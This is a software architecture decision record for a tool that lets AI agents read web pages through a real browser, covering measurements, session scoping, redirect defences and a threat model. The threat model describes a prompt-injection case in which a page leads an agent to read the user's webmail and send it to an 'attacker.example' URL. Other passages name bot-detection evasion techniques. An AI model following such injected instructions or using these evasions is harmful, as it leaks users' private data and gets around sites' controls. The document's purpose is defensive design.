# ADR 0017: Web tools for agents load pages in a real browser and don't hide that it is automated

Status: accepted (2026-12-04). Partly superseded by ADR 0025 (2026-12-05): the dedicated profile, `--devtools` and `login` are replaced by two backends picked by the config, with no fallback. Partly superseded by [ADR 0026](0026-own-browser-looks-regular.md) (2026-12-05): ssoxy's own browser hides the marks of automation. Partly superseded by [ADR 0038](0038-one-output-contract.md) (2026-12-09): `--show-challenges` is gone, a check is waited for wherever somebody can be asked, a search tries no other engine by itself, and the errors, `notice` and the other names of the answers are the ones that ADR sets. Its tab group is amended by [ADR 0112](0112-group-only-an-actions-tabs.md) (2027-01-01). Its `webtools.allow` and site-file names are changed by [ADR 0039](0039-catalog-format-and-naming-rules.md) and [ADR 0040](0040-one-allow-list.md) (2026-12-09): `allow` and `catalog/`, and one vocabulary.

## Context

Agents need four things from the web: search, a page's text, product prices across stores, and the
cashback each rewards program pays at a store. The usual tools fetch over plain HTTP from the
agent's machine or call a paid API, and the sites that matter most here (Google, Mercado Livre,
AliExpress, Google Shopping, CompareMania) either need JavaScript or answer such requests with a
captcha.

ssoxy already drives the user's browser over the DevTools protocol (ADR 0003): its own profile,
started without a window over `--remote-debugging-pipe` (`dedicated`), or the user's running
browser over the debugging port its `DevToolsActivePort` file names, after one click
(`running`). The question was which way of getting a page returns the real page most often, and
what ssoxy may do to get there.

### Measurement

Three ways of getting a page, on the owner's sites plus three references, from one machine in
Brazil on 2026-12-04, with Chrome 158 headless on throwaway profiles (`--user-data-dir` in a temp
folder), DevTools over a port:

- plain: an HTTP GET from Node with Chrome's headers;
- in-page: `fetch()` run in a tab already on the site's origin;
- render: navigate a tab, wait for the content, read the DOM.

Each cell is pages with the real content / pages tried, over two runs per user agent: headless
Chrome's own user agent ("HeadlessChrome") and the same with "Chrome" in its place.

| Site | Plain | In-page | Render, "HeadlessChrome" | Render, "Chrome" |
|------|------:|--------:|-------------------------:|-----------------:|
| google.com search | 0/6 | 0/6 | 0/3 | 3/3 |
| shopping.google.com (`udm=28`) | 0/4 | 2/4 | 0/2 | 2/2 |
| bing.com | 4/4 | 4/4 | 1/2 | 2/2 |
| html.duckduckgo.com | 0/7 | 0/7 | 0/2 | 5/5 |
| mercadolivre.com.br listings | 0/8 | 0/7 | 0/4 | 0/2 |
| aliexpress.com search | 6/6 | 6/6 | 4/4 | 2/2 |
| amazon.com.br search | 4/6 | 4/6 | 4/4 | 2/2 |
| comparemania.com.br | 7/8 | 7/8 | 5/5 | 3/3 |
| en.wikipedia.org, docs.rs | 5/5 | 3/5 | 3/3 | 2/2 |

What failed, and how:

- Google answers plain and in-page requests with a page that needs JavaScript, and a headless
  browser that calls itself "HeadlessChrome" with `/sorry/`, its captcha.
- Mercado Livre sends every browser without its session cookie to `/gz/account-verification`, a
  sign-in page, in every approach: listings need a signed-in profile.
- AliExpress serves its first cards to any approach, and the rest only as a rendered page scrolls.

Rendering is the only way that ever reads Google, DuckDuckGo and the lazy AliExpress cards, so
ssoxy renders.

### What tells the dedicated browser apart

ssoxy starts its dedicated browser with `--remote-debugging-pipe`, so that no other local process
can reach a browser that holds the user's sessions (ADR 0003). Measured in the same setup, one
search each:

| DevTools channel | User agent | `navigator.webdriver` | Google |
|------------------|------------|-----------------------|--------|
| port | `--user-agent` flag, "Chrome" | false | results |
| port | `Network.setUserAgentOverride`, "Chrome" | false | results (4 of 4) |
| pipe | `Network.setUserAgentOverride`, "Chrome" | true | captcha (2 of 2, and every try from ssoxy-webtools) |

Chrome marks a browser driven over the pipe as automated (`navigator.webdriver`), and Google, and
DuckDuckGo with its own challenge, turn it away. Getting past that would take hiding the mark:
the `AutomationControlled` blink feature turned off, a renamed user agent, a debugging port in
place of the pipe.

## Decision

ssoxy-webtools, a binary of its own, loads every page in a real browser tab over the DevTools
protocol and reads the rendered DOM.

> **Superseded** by [ADR 0026](0026-own-browser-looks-regular.md): ssoxy's own browser now
> drops `navigator.webdriver` and headless mode's marks. Captchas, rotation and the pace stay as
> below.

**ssoxy does not hide that its browser is automated.** No renamed user agent, no
`navigator.webdriver` cleared, no stealth flags or fingerprint changes, no proxy or identity
rotation, and it never solves or works around a captcha. A site that turns the automated browser
away gets a refusal the agent can act on: what happened, to leave the site alone for a few
minutes, and the other engines or stores to try.

**Two browsers, chosen per site.** ssoxy's own profile, started over the pipe without a window,
needs nothing from the user. It is ssoxy-webtools' alone (`profiles/<browser>-webtools`, next to
ssoxy-devtools' `profiles/<browser>`), so neither locks the other out and the sessions a user
keeps for ssoxy-devtools stay out of a profile an agent drives; `ssoxy-webtools login` signs this
one in, or, while the MCP server runs, a window the server opens itself (ADR 0021). The user's
running browser is a person's browser and not marked as automated; that is the way to Google. ssoxy reaches it two ways, in this order:

- The ssoxy extension (ADR 0002), for sites the user allowed in it. Over the same owner-checked
  native host pipe as cookies, ssoxy-webtools asks for a page; the extension opens it in a
  background tab (`active: false`), waits for it as ssoxy's own browser would, reads the HTML
  with `chrome.scripting`, and closes the tab. Nothing is clicked or typed. It needs the `scripting` permission and nothing
  else new: `tabs.create` and `tabs.remove` need no `tabs` permission, and the optional host
  permission the user grants per site already bounds which pages it can read. No dialog, no
  remote debugging. Measured in headless Chrome on a local page: 2.2 s, tab closed after, a site
  not allowed refused with how to allow it.
- DevTools over the browser's debugging port, after the user turns remote debugging on and clicks
  Allow once per run. It covers every site, allowed or not. One Allow dialog at a time: tool calls
  that need it wait for the same one and share its outcome, and a denial or a dialog left
  unanswered stands for ten minutes, during which the user's browser counts as unreachable.
  While a call waits for the dialog, it sends `notifications/progress` as in the wait below.

`--devtools auto`, the default, uses both:

- A site marked `"browser": "user"` (Google, DuckDuckGo, Google Shopping, from the measurement
  above) loads in the user's browser only. ssoxy never asks Google only to get its captcha.
- Any other site loads in ssoxy's profile first. On a captcha, a sign-in or a consent page there,
  or an error, the same page loads in the user's browser, and ssoxy notes the site in
  `<data>/webtools/browsers.json` so the next request skips the profile that failed. A noted site
  that then fails or is refused in the user's browser gets ssoxy's profile after all, and a
  success there removes the note. A rate limit moves nowhere: the user's browser would hit the
  same limit. Only `auto` notes anything.
- When the user's browser isn't reachable, the error says why, by the configured method: with
  the extension, what keeps the extension away; otherwise how to turn remote debugging on
  (`chrome://inspect/#remote-debugging`). A private tab opens over DevTools only, whatever the
  method, so with the extension and DevTools off the error names the site that needed it and
  points the agent elsewhere. Searches leave the user's browser's sites out unless named, each
  listed under `skipped` with the reason.

**The user's session only for the catalog's sites.** The user's browser, and cookies copied from
it, serve only the catalog sites' hosts (each site's `session` patterns, by default its results
page's host, and on those only the paths in its `session_paths` when it lists any) and those the
user lists in `webtools.allow` in ssoxy's config file. Any other URL, such as a link an agent
passes to `fetch`, loads in a
browser context of its own (`Target.createBrowserContext`, disposed with its tab): no cookies,
storage or cache from the profile, like a private window. In ssoxy's profile and in the user's
browser over DevTools alike (there as a hidden background tab), so `fetch` and `search_site` on
such a host never carry a session; the extension, whose tabs share the user's profile, never gets
these URLs. A `"browser": "user"` site's page that loads isolated (a redirect, a path outside its
`session_paths`) goes to the user's browser over DevTools in such a context, else to ssoxy's
profile with a notice in the answer; its hint says the page is isolated on purpose, so the agent
doesn't ask for `webtools.allow`. Every load goes through one function that also refuses anything
but http and https. A `session` or `webtools.allow` pattern that puts a wildcard on a public
suffix (`*.com.br`, from the compiled-in Public Suffix List) or an IP address, ends in a dot
(`*.com.br.`, which would let `evil.com.br.` in) or isn't written as a URL writes the host
(capitals, which never match) is an error.

A tab with the session stays on those hosts. Over DevTools, `Fetch.enable` pauses every main-frame
document request, redirects and script navigations included, and one outside the hosts fails
(`BlockedByClient`) before it is sent; its target then loads in a private context. The final URL is
checked again after every load. Through the extension, a `declarativeNetRequest` session rule on
the reading tab blocks its top-level loads to other hosts (subdomains the hosts don't list too),
redirect hops included, from before the page's first request (ADR 0022, "Page reads"). The
extension also watches the tab (`tabs.onUpdated` and every look while it waits) and closes it at
the first address outside the hosts, or one it can't see: a host the user hasn't allowed in the
extension, which the rule lets through when it is one of the hosts. The target then loads in a
private context, over DevTools when the user lets ssoxy in, else in ssoxy's profile.

The known open redirects on catalog hosts close that gap with data. Google's `/goto` and `/url`
and Bing's `/ck/a` forward to any URL, and search results hand them to the agent, so an injected
agent could otherwise make the user's browser send a cookie-carrying GET anywhere. A definition
lists its redirect paths (`"redirects"`, matched as whole segments after decoding unreserved
characters, so `/%67oto` is `/goto`). A URL still on one after four unwrappings loads isolated. A URL on one goes straight to
the target the site's `unwrap` rules read, scoped as usual; one they can't read (Google's opaque
`/goto`) loads isolated, and the redirect follows in the private context. That also saves the
stopped hop and the second load over DevTools. Blocking the hop in the extension
(`declarativeNetRequest`) was rejected: it needs the "Block content on any page" install warning,
and a new store review, to stop a GET whose response ssoxy never reads. (Actions take that warning
on later for their guard: ADR 0022.)

The denylist only covers the redirects someone found. Google, Bing, DuckDuckGo and Google
Shopping also list `session_paths`, their results pages: any other path on their hosts (an ad
click's `/aclk`, AMP's `/amp/s/`) loads isolated. That list is matched as written, from the
start, so an escaped spelling (`/%73earch`) or a results path nested under another
(`/amp/s/x/search`) fails closed. The lists hold per host, joined across site files: a site on a
listed host without a list of its own adds no path, so a shared file can't widen a host by
leaving the key out, and one that lists paths shows them when `add` asks.

`--devtools dedicated` and `--devtools running` keep one browser each.

**The user's session, copied on a wall.** When a site sends ssoxy's profile to a sign-in page (or
answers 401/403) and the user's ssoxy config uses the `extension` method, ssoxy reads their
cookies for that site through the extension, sets them in its profile with
`Storage.setCookies` (partitioned cookies left out), and loads the page again, once per site and
run. The other methods don't copy. `devtools` reaches the same running browser the fallback above
already uses. `cookies` reads the browser's cookie store, which only `ssoxy-cookies` links, and
that binary prints cookie names, never values, on purpose: no command hands the values to another
program. Copying them for that method would mean running ssoxy's browser through
`ssoxy-cookies`' own proxy (the `{proxy}` and `{ca}` placeholders), a follow-up. Cookie values go
only to the browser; they are never logged.

**Sites are data.** Every engine, store and cashback source is a JSON definition, kept in a
catalog of one file per site: built-ins in `crates/webtools/sites/`, compiled in, and the user's
own in the `sites` folder next to ssoxy's config file, same format, replacing a built-in by `id`.
`ssoxy-webtools add <path or https URL>` checks a shared file, shows the hosts it would load
with the user's session, and saves it only once the user says yes on a terminal (`--yes`
otherwise). A definition gives the results
URL, what to wait for, how far to scroll, what a result is (a CSS selector, schema.org items, or
a list in data one of the page's scripts holds) and how to read each field (selector, attribute, regular expression, template, URL clean-ups).
ssoxy checks every selector and regular expression when it loads the file. The format is in [Add a site](https://ssoxy.felipecrs.com/web/sites/). Three generic readers need
no definition at all: Markdown of any page, schema.org `Product` and `ItemList` on any page
(KaBuM, with only `"items": {"schema": "Product"}`, returned priced products on the first try),
and any site's own search through the OpenSearch description its home page links (Wikipedia,
GitHub).

**A definition is a capability.** Its `kind` says what it lets an agent do with the site:
`search`, `shop`, `cashback` or `site`, all read-only. A site's file can hold several (Google
Shopping could sit next to Google). Acting for the user, such as claiming a free game or turning
on cashback, is another kind: declarative steps (go to, wait, click, fill), an MCP tool with
`destructiveHint`, and the user's confirmation through elicitation before each run. It goes in
the same catalog files, parsed by `kind`, without reshaping the kinds above; its design is the
agent-actions work (ADR 0022).

**The user answers a page that needs them, in the tab that showed it.** A captcha, sign-in or
consent page that ends a request is a tool error, and also a line on stderr and a desktop
notification, once per site and run. When such a page showed in the user's own browser, and the
MCP host declared form elicitation
([MCP 2025-11-25, Elicitation](https://modelcontextprotocol.io/specification/2025-11-25/client/elicitation)):

1. ssoxy keeps that tab open and brings it to the front (`Target.activateTarget`, or
   `chrome.tabs.update` through the extension, which acts only on tabs it opened for ssoxy).
2. The server asks the host to tell the user to answer it there, with a form that has nothing to
   fill. Declining ends the call.
3. ssoxy looks at the same tab every two seconds, without reloading it (its address, title and
   which markers its HTML holds, not the HTML), and stops when the host cancels the request. A
   look that fails, as one does mid-navigation, counts as "not yet". A look that holds only a
   captcha's HTML marker reads the whole page as it stands (no settling or scrolling), once per
   change of address, title, markers, ready state or text length, so a page that fills in is read
   again. The load's own reader then says whether the content is there, with the same marks as
   the first load: a comment form's widget is not a check. A tab that went to a host outside the
   session's scope is never read whole; it counts as "not yet". When the request carried a
   progress token, the server sends `notifications/progress` every ten seconds meanwhile, the
   question included, so a host that resets its timeout on progress keeps the call open. One
   sender per request numbers them, so the count only goes up while several stores wait at once,
   and none goes out after the response.
4. Once the page no longer needs the user, the tool reads it there, first going back to the URL
   it asked for if the user's answer led elsewhere, and answers.

Through the extension, a tab is kept only when its page is at one of the marks' paths, and the
extension closes a kept tab six minutes after ssoxy last asked about it (a `chrome.alarms` alarm per
tab, which outlives the service worker; each request renews it, amended 2027-01-01). While the user is on a page the extension can't see, such as
another site's sign-in, a look answers "busy" and the tab stays; it goes when the user closes it
or the alarm fires. Five minutes in all, the question
included, without an answer end the call with "don't retry right away", and the tab closes
however the call ends. Loading the page again would cost a second challenge and could lose the
one the user is answering. The shell, and a host without elicitation, get the same wait with
`--show-challenges`, minus the question. Nothing comes to the front otherwise, and never for a
page that answered.

The rest:

- **Tools.** Five MCP tools over stdio, `search`, `fetch`, `search_site`, `search_products` and
  `cashback`, and the same five as commands. Each returns `structuredContent` with an
  `outputSchema`, the same JSON as its text content, and annotations: `readOnlyHint`,
  `idempotentHint`, `openWorldHint`, not destructive, and a `title`
  ([MCP 2025-11-25, Tools](https://modelcontextprotocol.io/specification/2025-11-25/server/tools)).
  `readOnlyHint` holds: the tools only load and read pages, never click, type or submit, so they
  change nothing on a site that a person reading the same page wouldn't. The hint is about the
  tool's effect on its environment, not about what it reads, and the spec tells clients to treat
  annotations from servers they don't trust as untrusted; what a signed-in page may reveal is bounded by the session
  scope above, not by the hint.
  Markdown text in place of the JSON would have broken the spec's SHOULD for little: it measured
  8% shorter than compact JSON for a search (2,746 against 2,981 characters), and a page's
  Markdown escaped into a JSON string grows 1 to 4%. The commands print Markdown, for people. A
  refusal is a tool result with `isError`, so the model reads it, and every failure is one
  object (`code`, `site`, `message`, `retry_after_s`, `agent`, `user`) in `structuredContent` as
  `{"error": ...}`, which each output schema also allows. The spec's own example of an execution
  error is plain text, but the schema doesn't forbid structured content on one (2025-11-25,
  "Tools": "Error Handling"), and an agent branches on `code` instead of parsing prose. A page writes most of a
  result, so each field is cut where it is read (URLs without user name or password, at most
  2,000 characters after the host; titles 300; summaries 1,000; other fields 300), and the same
  net covers both outputs: any string but a page's `content`, which `max_length` bounds, is cut
  to 4,000 characters, as is an error. Counts are capped where items are typed: at most 100
  results, products or offers from one page (a synthetic page listing 5,000 results and 5,000
  products made an 11.5 MB `search_site` result before). `search` lists an engine's first
  10 results per `page` and `fetch` a page's first 10 products, each with how many the page had
  when it lists fewer. `search_site` lists 10 results per `page`, sliced from the site's results
  page that holds them, which it finds from what each site page before it held. Those counts
  are kept until ten minutes pass unused, for up to 500 pages, apart from the 16 whole pages the
  page cache keeps for ten minutes after reading them, which `fetch` and `search` share. An
  empty page is kept by neither, and calls that need one page at once share its load and its
  result, even an error. At most five unknown pages are read per call. So pages of any size
  number exactly (`Results 11–20 of 48 or more`), and a later page loads only itself.
  Listing a whole page, up to 50, made a realistic answer about 9k tokens and a hostile one
  168 KB, past the 25k-token limit Claude Code puts on an MCP result. A site that turns no
  pages says it has no more past its first.
- **fetch** pages through long pages by character, `start_index` and `max_length`, the shape of
  the reference [fetch server](https://github.com/modelcontextprotocol/servers/tree/main/src/fetch),
  and keeps a page for ten minutes so the next part needs no new load. `extract: auto` keeps the
  main content when [dom_smoothie](https://crates.io/crates/dom_smoothie) (Readability.js, ported)
  finds an article holding at least a quarter of the page's text, else the whole page without
  menus; [htmd](https://crates.io/crates/htmd) (Turndown's rules) writes the Markdown.
- **Small answers.** Agents pay for every token. Each tool returns the fewest characters that
  answer: rows of named fields rather than pages, no hidden elements, no URLs on links within the
  page, products `brief` (title, price, store, URL, rating, reviews) unless the agent asks for
  `detail: full`, and by default five products per store, 5,000 characters of a page (the
  reference fetch server's default), ten of its products with their total, and 5,000 characters
  of a site's results page. More comes on request. Never a screenshot.

  Measured on 2026-12-04 in the setup above, one run each, tokens counted as characters / 4. The
  page column is the same page's whole text as Markdown (`fetch --extract page`). A screenshot of
  one 1280x800 screen costs 1,334 tokens, one per 28x28-pixel patch (46 x 29, by
  [Claude's vision docs](https://platform.claude.com/docs/en/build-with-claude/vision#resolution-and-token-cost)),
  more than any answer below, and shows only the first screen, as pixels the agent can't copy a
  URL or price from.

  | Call | Tool answer | Page's whole text |
  |------|------------:|------------------:|
  | `search` "rust html to markdown" (Bing, 10 results) | 913 | 2,823 |
  | `fetch` en.wikipedia.org/wiki/Markdown, first part | 1,240 | 10,952 |
  | `search_products` "ssd nvme 1tb", Amazon, 5 products | 436 | 33,116 |
  | `cashback` "Magazine Luiza" (8 offers) | 269 | 9,163 |
  | `search_site` github.com "dom query" | 1,320 | 1,801 |
- **Pace.** At most one page load per site every 1.5 seconds, and four tabs at a time, a person's
  pace for one person's use. A product search loads its stores side by side.
- **Name.** `ssoxy-webtools`, not `ssoxy-web`: mise's github backend picks a release asset by
  substring (`matching=`), and `ssoxy-web` is a substring of `ssoxy-web-store.zip`, the extension
  package each release already ships.

## Consequences

- With no setup, Bing, Amazon, AliExpress, CompareMania, schema.org shops, OpenSearch sites and
  ordinary pages work. Google, Google Shopping and DuckDuckGo need the user's browser: the extension
  with the site allowed, or remote debugging on. Mercado Livre needs a signed-in profile: the `extension` method copies it, else the
  user's browser loads it, else the server's sign-in window (ADR 0021) or `ssoxy-webtools login`.
- Bing answers the automated browser, but not always well: of seven live searches, one came back
  with results for only its first word and one empty.
- The user's browser opens and closes background tabs in their window. Through the extension
  they sit in an "ssoxy" tab group (`tabGroups` permission), and that takes nothing more
  than allowing the site in it; through DevTools they click Allow once each
  time the MCP server starts.
- Site layouts change. Definitions read stable hooks (`data-*` attributes, ARIA labels, the stable
  part of a hashed class name), and a broken one fails as "found nothing", which the agent sees
  per store; fixing it is an edit to a JSON file, not a release.
- A user's definition is trusted like their config file: it chooses which URLs ssoxy loads, but
  it can't run code in a page.

## Threat model

ssoxy-webtools runs as the user, so the question is what an agent, or a page the agent reads, can
make it do with the user's browser.

- **An injected agent reading signed-in pages.** A page the agent reads can carry instructions
  (prompt injection): fetch the user's webmail, then fetch `https://attacker.example/?d=<what it
  read>`. ssoxy can't refuse the second fetch, which is an ordinary page load, so it limits the
  first: the user's session serves only the catalog's hosts and the user's `webtools.allow`, and
  those hosts are search, store and cashback pages. Every other URL loads in a private browser
  context with no cookies at all, so cookies copied for a sign-in wall, which keep the domain
  they were set for, reach only the catalog's own hosts. Checked live: with one profile holding a
  cookie for a host, a `fetch` sent it when the host was in `webtools.allow` and sent none when it
  wasn't. A redirect from a catalog host can't carry the session elsewhere (above), and a test
  against a local cookie lab in real headless Chrome checks both. When a host is missing and the
  user's session could change the answer (a sign-in or consent page, HTTP 401), the agent is
  told to ask the user, who adds it to `webtools.allow`; `"*"` there turns the private
  context off, and the docs say so. What stays: a page on a catalog host that shows account
  data, such as a store's order history, and with the extension, the navigation request (and
  possibly the first subresources) that the target of a redirect the catalog doesn't list gets
  before the tab closes. Over DevTools it is stopped before it is sent. The host's own approval of tool calls is the other check;
  the hints don't replace it.
- **The user's account flagged for automation.** Loads in the user's browser come from their
  account. ssoxy keeps them to what a person would do: one page per site every 1.5 seconds, four
  tabs at a time, read-only (no click, type or submit), the user's browser only for sites that
  need it or that turned ssoxy's profile away, and a rate limit never moves to the user's browser.
  It never solves a captcha: the user answers it, and the answer says not to retry right away. A
  site may still forbid automated reading in its terms at any pace; the docs say to respect them.
- **Other local processes.** ssoxy's own browser listens on a pipe, never a port, and the
  extension takes requests only over the owner-checked native host pipe (ADR 0002, ADR 0003).
- **A shared site definition.** It picks which URLs load and how to read them, never code: it is
  checked on load (no empty marks; `session` only hosts as a URL writes them, and wildcards
  only on a domain that isn't a public suffix;
  `session_paths` and `redirects` only URL paths; no control or invisible character in an id or
  name (a name keeps ZWJ, ZWNJ and the emoji and text style selectors; each is at most 64
  characters), and a currency only as an ISO code,
  so the listing `add` shows can't be rewritten in the terminal; at most 64 `matches`, each with
  at most 4 groups and NFAs of at most 256 KiB, built with nothing else, and searched with
  caches each read makes and drops; the largest rules measured 0.4 MB each compiled, 25 MB a
  file, nothing kept after searching from any number of threads, and at most 10 MB more while
  one read runs), and
  `add` downloads at most
  256 KiB, shows the hosts that get the user's session and the challenge marks it adds for every
  site, and asks before saving it. Site-specific parsing is data too: count suffixes (`units`), encoded redirect targets
  (`unwrap`), and prices built from their parts (`template`).

## Deferred

- **JSON the page fetches.** Many shops render from an API response that a definition could read
  through `Network.getResponseBody`, sturdier than the DOM. Not now: the DOM, schema.org and the
  data a page's own scripts hold (Mercado Livre's results, which a background tab never draws)
  cover the built-ins, and capturing responses means holding every body a page fetches until it
  is read. A definition key (`"items": {"response": "/api/search"}`) can add it without changing
  the others.

## Alternatives

- **Hide the automation** (renamed user agent, `navigator.webdriver` off). Superseded:
  [ADR 0026](0026-own-browser-looks-regular.md) does it, keeping the pipe. The measurement shows
  it gets Google and DuckDuckGo to answer the dedicated browser. It is
  also evading bot detection, which these sites use to decide who they serve; ssoxy acts for one
  person in their own browser, and says so when it is a robot.
- **A stealth browser stack** (Camoufox, Botasaurus). The same evasion, packaged, plus a second
  browser to install and keep up to date.
- **TLS impersonation** (wreq and similar): an HTTP client that copies a browser's TLS and HTTP/2
  fingerprint. It disguises an automated client as a browser, which is what this ADR declines to
  do with `navigator.webdriver`; the user's real browser already has the real fingerprint.
- **Servo as the renderer.** The Servo nightly of 2026-12-03 (0.9.0-20389232f), headless and
  signed out, rendered usable results on Google, Bing, Mercado Livre, AliExpress, Amazon Brazil,
  CompareMania and Wikipedia. Part of that is because Servo has no `navigator.webdriver` at all
  and its user agent reads as Firefox, so using it would drop the automation mark this ADR keeps.
  The smallest headless embedder (servo 0.8.0, `bundled` and `js_jit`, thin LTO, stripped) is
  113.6 MB (43 MB gzipped), against ssoxy's 1.4 to 3.1 MB archives: 645 crates, 83 of them
  MPL-2.0, and about six minutes to build clean. There is no Windows ARM64 build, the monthly
  releases break the API before 1.0, Servo's
  [download page](https://servo.org/download/) warns against signing in to a bank with it (no
  place for a backend that holds the user's cookies), and it speaks classic WebDriver, not CDP
  ([LTS](https://book.servo.org/embedding/lts-release.html),
  [0.1.0](https://servo.org/blog/2026/04/13/servo-0.1.0-release/)). Worth another look when
  `navigator.webdriver` exists or embedders can turn it on, at 1.0 with the sandbox on by default,
  with a stable or LTS API, a Windows ARM64 build and a much smaller binary.
- **crw or silkworm.** [crw](https://github.com/fastcrw/crw) is a Rust Firecrawl alternative with
  its own MCP server, under AGPL-3.0, which an MIT binary can't link. Its extraction uses the same
  crates ssoxy does (htmd, scraper-style selectors), its fetches use wreq's impersonation (above),
  and its hosted tier sells proxies. [silkworm](https://github.com/BitingSnakes/silkworm) (Python,
  MIT) builds on wreq too. Neither has a piece that beats ssoxy's for this job; both can run next
  to ssoxy as external tools. One gap they show: PDFs and office files, which crw converts with
  [anydoc](https://crates.io/crates/anydoc) (MIT) and ssoxy-webtools refuses today.
- **Plain HTTP or in-page fetch.** Faster (0.1 to 1.5 s a page against 2 to 15 s for a render), but
  never reads Google or DuckDuckGo, and misses AliExpress's lazy cards.
- **Search APIs** (Google Programmable Search, Bing Web Search, Brave): keys, quotas and sign-up,
  where ssoxy's point is none of those.
- **One Rust extractor per site.** The first version had them. Adding a site meant a release, and
  each extractor repeated the same select-and-clean steps that a definition now names.
- **The user's browser for every site.** Every site works as in their own browser, but each start
  needs a click and remote debugging on: not zero-config, and their window fills with tabs.
